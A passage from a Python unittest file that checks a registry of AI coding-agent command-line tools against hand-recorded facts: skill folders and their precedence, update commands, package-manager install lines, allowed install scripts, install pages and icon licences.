        }  # fmt: skip
        said = {name: agent["instructions"] for name, agent in self.agents.items() if "instructions" in agent}
        self.assertEqual(said, read)

    def test_where_the_skills_are_and_whose_go_first_is_as_it_was_read(self):
        # By hand, from the pages and the source of the makers on 2026-12-30: the folders above skills, those of
        # the user, its variable and those of the project; what one is known by; whose go first, None where that
        # is not known or the order goes across the two; and how one is written in a chat.
        both = "name-or-path"
        read = {
            "amp": (".config/agents .agents .config/amp .claude", None, ".agents .claude", "name", None, None),
            "antigravity": (".gemini/antigravity-cli .gemini .gemini/config .agents", None, ".agents", both, None, "/{id}"),
            "auggie": (".augment .claude .agents", None, ".augment .claude .agents", "name", None, "/skill:{id}"),
            "autohand": (".autohand .agents .agent .claude .codex", "AUTOHAND_HOME", ".autohand .agents .agent .claude", "name", "project", None),
            "bob": (".bob", None, ".bob", "path", "project", None),
            "claude": (".claude", "CLAUDE_CONFIG_DIR", ".claude", both, "user", "/{id}"),
            "cline": (".agents .cline", None, ".agents .claude .cline .clinerules", both, "user", None),
            "codebuddy-code": (".codebuddy .agents", None, ".codebuddy .agents", both, "project", "/{id}"),
            "codex": (".codex .agents", "CODEX_HOME", ".agents .codex", both, "both", "/${id}"),
            "crow-cli": (".agents", None, ".agent .agents .claude .codex .cursor .gemini .github .opencode", "name", "project", None),
            "deepagents": (None, None, ".deepagents", "name", None, None),
            "deepseek": (".dsh .agents", "DSH_HOME", ".dsh .agents", "name", "project", None),
            "devin": (".config/devin .agents .claude .codex .copilot .kiro", None, ".devin .agents .claude .codex .github .windsurf .codeium .kiro", "path", None, "/{id}"),
            "dirac": (".ai .claude .agents .dirac", None, ".agents .ai .claude .dirac .diracrules", "name", "user", "/{id}"),
            "factory-droid": (".factory .agents .agent", None, ".factory .agents .agent", "name", "project", "/{id}"),
            "fast-agent": (None, None, ".claude .agents .fast-agent", "name", None, None),
            "gemini": (".agents .gemini", None, ".agents .gemini", "name", "project", None),
            "gitlab-duo": (None, None, ".agents", "name", None, None),
            "glm-acp-agent": (".claude", None, ".claude", "path", "project", "/{id}"),
            "goose": (".agents .config/goose .claude .config/agents", None, ".agents .goose .claude", "name", "project", "/{id}"),
            "grok-build": (".grok .agents .claude .cursor", "GROK_HOME", ".grok .agents .claude .cursor", both, "project", "/{id}"),
            "harn": (".harn", None, ".harn", both, "project", None),
            "hermes": (".hermes", "HERMES_HOME", ".hermes .agents", both, "project", "/{id}"),
            "junie": (".junie .agents", None, ".junie .agents", "name", "project", "/{id}"),
            "kilo": (".kilo .kilocode .config/kilo .agents .claude", None, ".kilo .kilocode .agents .claude", "name", None, "/{id}"),
            "kimchi": (".config/kimchi/harness", "KIMCHI_CODING_AGENT_DIR", ".kimchi", both, None, "/skill:{id}"),
            "kimi-code": (".kimi-code .agents", "KIMI_CODE_HOME", ".kimi-code .agents", "name", "project", "/skill:{id}"),
            "kiro": (".kiro .agents", "KIRO_HOME", ".kiro .agents", "name", "project", "/{id}"),
            "minimax-code": (".minimax .claude .codex .agents", "MINIMAX_DATA_DIR", ".minimax .claude .agents", both, "project", None),
            "minion-code": (".claude .minion", None, ".claude .minion", "name", "project", None),
            "mistral-vibe": (".vibe .agents", "VIBE_HOME", ".vibe .agents", "name", "project", "/{id}"),
            "muse-code": (".config/muse .agents .claude .codex", None, ".agents", "path", None, "/{id}"),
            "omp": (".omp/agent .agent .agents", "PI_CODING_AGENT_DIR", ".omp .claude .agent .agents .codex .opencode", "name", None, "/skill:{id}"),
            "opencode": (".config/opencode .agents .claude", "OPENCODE_CONFIG_DIR", ".opencode .agents .claude", "path", None, "/{id}"),
            "pi": (".pi/agent .agents", "PI_CODING_AGENT_DIR", ".pi .agents", both, "project", "/skill:{id}"),
            "poolside": (".config/poolside .agents", None, ".poolside .agents", "name", None, "/{id}"),
            "qoder": (".qoder", "QODER_CONFIG_DIR", ".qoder", "name", "user", "/{id}"),
            "qoder-cn": (".qoder-cn", "QODERCN_CONFIG_DIR", ".qoder", "name", "user", "/{id}"),
            "qwen-code": (".qwen .agents", "QWEN_HOME", ".qwen .agents", "name", "project", "/{id}"),
            "sigit": (".config/sigit .claude", "SIGIT_CONFIG_DIR", ".sigit .claude", "name", "project", "/{id}"),
            "stakpak": (".stakpak", None, ".stakpak", "name", "project", None),
            "vtcode": (".agents .claude", None, ".agents .claude", "name", "project", None),
        }  # fmt: skip

        def as_read(its):
            lists = (its.get(key) for key in ("user", "project"))
            user, project = (it and " ".join(folder.removesuffix("/skills") for folder in it) for it in lists)
            return (user, its.get("user-variable"), project, its["id"], its.get("first"), its.get("command"))

        said = {name: as_read(agent["skills"]) for name, agent in self.agents.items() if "skills" in agent}
        self.assertEqual(said, read)
        none = {"cortex-code", "corust-agent", "cursor", "dimcode", "jcode", "nova"}
        self.assertEqual(self.agents.keys() - said.keys(), none)

    def test_what_a_list_of_folders_of_skills_does_not_have_is_as_it_was_read(self):
        # By hand, on 2026-12-30. Without the first xmide says which of two goes first, and without the second
        # that a command is of a skill of the user's.
        its = {name: agent["skills"] for name, agent in self.agents.items() if "skills" in agent}
        not_known = {"devin", "factory-droid", "junie", "muse-code", "poolside"}
        self.assertEqual({name for name, it in its.items() if it.get("order-known") is False}, not_known)
        others = {"autohand", "crow-cli", "deepagents", "gitlab-duo", "opencode", "poolside"}
        self.assertEqual({name for name, it in its.items() if "others" in it}, others)

    def test_how_an_agent_is_updated_is_as_it_was_read(self):
        # By hand, from the pages and the source of the makers on 2026-12-30: the package of the agent's own
        # command and what it is run with, None where that is not said or where it is not sure what it does.
        read = {
            "auggie": ("@augmentcode/auggie", "upgrade"),
            "autohand": ("autohand-cli", None),
            "bob": ("@ibm/bob", None),
            "claude": ("@anthropic-ai/claude-code", "update"),
            "cline": ("cline", None),
            "codebuddy-code": ("@tencent-ai/codebuddy-code", "update"),
            "codex": ("@openai/codex", "update"),
            "deepagents": ("deepagents-acp", None),
            "devin": ("devin", None),
            "dimcode": ("dimcode", None),
            "dirac": ("dirac-cli", "update"),
            "factory-droid": ("droid", None),
            "gemini": ("@google/gemini-cli", None),
            "grok-build": ("@xai-official/grok", "update"),
            "kilo": ("@kilocode/cli", "upgrade"),
            "kimi-code": ("@moonshot-ai/kimi-code", "upgrade"),
            "minimax-code": ("@minimax-ai/code", "update"),
            "nova": ("@compass-ai/nova", None),
            "omp": ("@oh-my-pi/pi-coding-agent", "update"),
            "opencode": ("@opencode/cli", "upgrade"),
            "qoder": ("@qoder-ai/qodercli", None),
            "qoder-cn": ("@qodercn-ai/qoderclicn", None),
            "qwen-code": ("@qwen-code/qwen-code", "update"),
            "sigit": ("@getsigit/sigit", None),
        }
        its = {name: agent["updates"] for name, agent in self.agents.items() if "updates" in agent}
        self.assertEqual({name: (it["npm"], " ".join(it.get("run", [])) or None) for name, it in its.items()}, read)
        self.assertEqual({name: it["blocked-by"] for name, it in its.items() if "blocked-by" in it}, {"claude": "DISABLE_UPDATES"})
        self.assertFalse([name for name, it in its.items() if "channel" in it])
        # It is the package that the install line of the command gets, but for one that has no such line.
        self.assertEqual({name for name in its if "install" not in self.agents[name]}, {"autohand"})
        for name, it in its.items():
            if name == "autohand":
                continue
            self.assertIn(it["npm"], self.agents[name]["install"].removesuffix("@latest").replace("@latest ", " ").split())

    def test_what_an_install_line_gets_was_looked_at(self):
        # By hand, on 2026-12-30: what the scripts of these packages do beside putting the agent there is in the
        # README. Not there: autohand-cli, which installs a program that uses the computer.
        read = {
            "npm": "@agentclientprotocol/claude-agent-acp @agentclientprotocol/codex-acp @ampcode/cli "
            "@anthropic-ai/claude-code @augmentcode/auggie @compass-ai/nova @deepseek-ai/dsh @getsigit/sigit "
            "@google/gemini-cli @ibm/bob @jetbrains/junie @kilocode/cli @minimax-ai/code@latest "
            "@moonshot-ai/kimi-code @openai/codex @opencode/cli @qoder-ai/qodercli @qodercn-ai/qoderclicn "
            "@qwen-code/qwen-code @tencent-ai/codebuddy-code @xai-official/grok amp-acp cline deepagents-acp devin "
            "dimcode dirac-cli droid glm-acp-agent pi-acp",
            "bun": "@oh-my-pi/pi-coding-agent",
            "uv": "crow-cli fast-agent-mcp minion-code mistral-vibe",
            "cargo": "vtcode",
        }
        # Those that npm 12 runs too.
        allowed = {
            "@ampcode/cli", "@anthropic-ai/claude-code", "@jetbrains/junie", "@minimax-ai/code",
            "@officecli/officecli", "@opencode/cli", "better-sqlite3",
        }  # fmt: skip
        parts = [part for agent in self.agents.values() for part in (agent, agent.get("adapter", {}))]
        lines = [part["install"].split() for part in parts if "install" in part]
        found = {manager: set() for manager in read}
        for manager, *words in lines:
            words = [word for word in words[words.index("install") + 1 :] if word not in ("3.13", "3.14")]
            found[manager] |= {word for word in words if not word.startswith("-")}
        self.assertEqual({manager: " ".join(sorted(names)) for manager, names in found.items()}, read)
        flag = "--allow-scripts="
        named = {name for line in lines for word in line if word.startswith(flag) for name in word[len(flag) :].split(",")}
        self.assertEqual(named, allowed)

    def test_what_an_install_line_brings_is_as_it_was_read(self):
        # By hand too, on 2026-12-30: what else is there or is changed when the line was run.
        read = {
            "bob": ("OfficeCLI", "updates itself"),
            "grok-build": ("npm 11 or older", "~/.grok/bin", "~/.grok/config.toml"),
            "kimi-code": ("npm 11 or older", "kimi-legacy"),
        }
        its = {name: agent["install-brings"] for name, agent in self.agents.items() if "install-brings" in agent}
        self.assertEqual(its.keys(), read.keys())
        for name, words in read.items():
            for word in words:
                self.assertIn(word, its[name])
        self.assertFalse([name for name, agent in self.agents.items() if "install-brings" in agent.get("adapter", {})])

    def test_an_agent_that_can_be_another_program_has_the_names_of_both(self):
        # By hand too, on 2026-12-31: cursor-agent is Cursor's own command or Grok Build (TASK-881).
        self.assertEqual(self.agents["cursor"]["name"], "Cursor or Grok Build")
        self.assertEqual((self.agents["cursor"]["program"], self.agents["cursor"]["args"]), ("cursor-agent", ["acp"]))
        # What is not true of both is not said.
        of_one = {"unasked", "roles", "instructions", "skills", "updates", "reads-mcp-json", "terminal-resume", "connector-sign-in"}
        self.assertEqual(of_one & self.agents["cursor"].keys(), set())
        self.assertEqual([name for name, agent in self.agents.items() if agent["name"] == "Cursor"], [])

    def test_the_page_of_an_agent_without_an_install_line_says_how_to_install_it(self):
        # By hand too, on 2026-12-31: each was opened, and has how to install the command. None for one: Corust has only
        # archives and no page about them. That of Cursor is about Grok Build, which its command can be.
        read = {
            "antigravity": "https://antigravity.google/docs/install",
            "autohand": "https://github.com/autohandai/code-cli",
            "cortex-code": "https://docs.snowflake.com/en/user-guide/cortex-code/cortex-code-cli",
            "corust-agent": None,
            "cursor": "https://docs.grok.com/build/whats-new",
            "gitlab-duo": "https://docs.gitlab.com/user/gitlab_duo_cli/",
            "goose": "https://goose-docs.ai/docs/getting-started/installation",
            "harn": "https://harnlang.com/getting-started.html",
            "hermes": "https://hermesagent.com/docs/getting-started/installation",
            "jcode": "https://github.com/cnjack/jcode",
            "kimchi": "https://github.com/getkimchi/kimchi",
            "kiro": "https://kiro.dev/cli/",
            "muse-code": "https://dev.meta.ai/docs/muse-code",
            "poolside": "https://github.com/poolsideai/pool",
            "stakpak": "https://github.com/stakpak/agent",
        }
        its = {name: agent["how-to-install"] for name, agent in self.agents.items() if "how-to-install" in agent}
        self.assertEqual({name: how.get("page") for name, how in its.items()}, read)
        self.assertEqual({name for name, agent in self.agents.items() if "install" not in agent}, read.keys())
        # What the user has to know before going there.
        for name, word in {"autohand": "uses the computer", "kimchi": "Claude Code, Codex and OMP", "jcode": "1jehuang/jcode",
                           "hermes": "protocol", "corust-agent": "no page", "cursor": "is now Grok Build", "gitlab-duo": "npm"}.items():  # fmt: skip
            self.assertIn(word, its[name]["says"])
        self.assertEqual({name for name, how in its.items() if "Homebrew" in how["says"]}, {"goose", "kimchi", "stakpak"})

    def test_what_an_empty_list_of_tools_gives_is_said_only_where_it_is_known(self):
        # By hand too: a wrong "none" would tell the user that a role has no tools when it has all.
        read = {
            "claude": "none",
            "codebuddy-code": "none",
            "gemini": "none",
            "grok-build": "all",
            "kimi-code": "none",
            "mistral-vibe": "all",
            "omp": "none",
            "qwen-code": "all",
        }
        said = {name: agent.get("roles", {}).get("empty-tools") for name, agent in self.agents.items()}
        self.assertEqual({name: word for name, word in said.items() if word is not None}, read)

    def test_which_option_takes_a_role_is_as_it_was_read(self):
        # By hand too, from the source of the adapters. With another one xmide says nothing, or says of
        # something else that no role was found.
        said = {name: agent.get("roles", {}).get("session-option") for name, agent in self.agents.items()}
        said = {name: option for name, option in said.items() if option is not None}
        self.assertEqual(said, {"claude": "agent", "opencode": "mode"})

    def test_who_has_roles_and_who_has_none(self):
        its = {agent: self.agents[agent]["roles"] for agent in ("claude", "codex", "opencode")}
        self.assertEqual([it["format"] for it in its.values()], ["markdown", "toml", "markdown"])
        for agent in ("pi", "cline", "factory-droid", "devin"):
            self.assertNotIn("roles", self.agents[agent])

    def test_the_terms_of_every_icon_are_written_down(self):
        own, generic = (HERE / "ICONS.md").read_text().split("## With the generic icon: permission")
        for agents, page in ((True, own), (False, generic)):
            named = {name.strip() for row in re.findall(r"^\| ([^|]+) \|", page, re.M) for name in row.split(", ")}
            expected = {it["name"] for it in self.agents.values() if (it["icon"] != update.GENERIC) == agents}
            self.assertEqual(named - {"Agent"}, expected)
        licences = (HERE / "LICENSES").read_text()
        for file in (HERE / "icons").glob("*.svg"):
            if not file.name.startswith("generic"):
                self.assertIn(file.name, licences)


if __name__ == "__main__":
    unittest.main()
